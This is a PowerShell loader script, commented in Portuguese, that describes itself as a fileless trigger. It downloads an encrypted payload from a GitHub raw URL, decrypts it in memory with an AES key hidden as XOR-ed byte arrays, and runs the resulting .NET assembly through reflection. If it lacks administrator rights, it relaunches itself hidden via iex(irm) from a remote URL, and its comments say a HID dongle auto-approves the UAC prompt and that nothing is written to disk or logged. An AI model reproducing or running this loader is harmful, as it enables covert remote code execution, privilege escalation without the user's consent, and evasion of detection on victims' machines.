param([string]$BootUrl = 'https://raw.githubusercontent.com/r10sports2024-cmd/yunk-loader-updates/main/b_20261223j.dat')

# start.ps1 - gatilho fileless: baixa o boot.dat (bootstrap C# criptografado), descriptografa
# em memoria e executa. Sem arquivos .exe/.dll no disco e sem logs.
$selfUrl = 'https://raw.githubusercontent.com/r10sports2024-cmd/yunk-loader-updates/main/a_20261223f.ps1'
$ErrorActionPreference = 'SilentlyContinue'

# Se nao estiver elevado, reabre elevado (o dongle HID confirma o UAC com Alt+Y/Enter).
$id = [Security.Principal.WindowsIdentity]::GetCurrent()
$pr = New-Object Security.Principal.WindowsPrincipal($id)
if (-not $pr.IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)) {
    Start-Process powershell -Verb RunAs -WindowStyle Hidden -ArgumentList "-NoProfile -WindowStyle Hidden -Command `"iex(irm '$selfUrl')`""
    return
}

[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12
$wc = New-Object Net.WebClient
$wc.Headers.Add('User-Agent', 'YunkAuth/1.0')
$data = $wc.DownloadData($BootUrl)
if (-not $data -or $data.Length -lt 24) { return }

$A = [byte[]](0xCD,0x58,0x3F,0x57,0x62,0x0F,0x5C,0xDE,0x4E,0x14,0x68,0x2F,0xEB,0x6C,0x74,0x1D,0x78,0x06,0x49,0x44,0xA2,0xDE,0xF8,0x00,0xCA,0x41,0x8F,0xF4,0x12,0xD4,0x0B,0xFA)
$B = [byte[]](0xE7,0xD6,0x6D,0xCE,0xB8,0x6B,0xF2,0x5F,0x6A,0x95,0xF6,0xE0,0xC1,0x4C,0x17,0xF2,0x3A,0x86,0x8A,0x9A,0x97,0x84,0x89,0xCD,0x54,0x3A,0x03,0x57,0x25,0x17,0xB5,0x21)
$key = New-Object byte[] 32
for ($i = 0; $i -lt 32; $i++) { $key[$i] = [byte]($A[$i] -bxor $B[$i] -bxor [byte](($i * 37 + 0x5A) -band 0xFF)) }

if ([Text.Encoding]::ASCII.GetString($data, 0, 8) -ne 'YUNKCORE') { return }
$iv = New-Object byte[] 16
[Array]::Copy($data, 8, $iv, 0, 16)
$cipher = New-Object byte[] ($data.Length - 24)
[Array]::Copy($data, 24, $cipher, 0, $cipher.Length)
$aes = New-Object System.Security.Cryptography.AesManaged
$aes.KeySize = 256; $aes.Mode = 'CBC'; $aes.Padding = 'PKCS7'; $aes.Key = $key; $aes.IV = $iv
$dec = $aes.CreateDecryptor()
$plain = $dec.TransformFinalBlock($cipher, 0, $cipher.Length)

$asm = [Reflection.Assembly]::Load($plain)
$t = $asm.GetType('YunkBoot.Auto')
$r = $t.GetMethod('Run').Invoke($null, @())
Write-Output $r

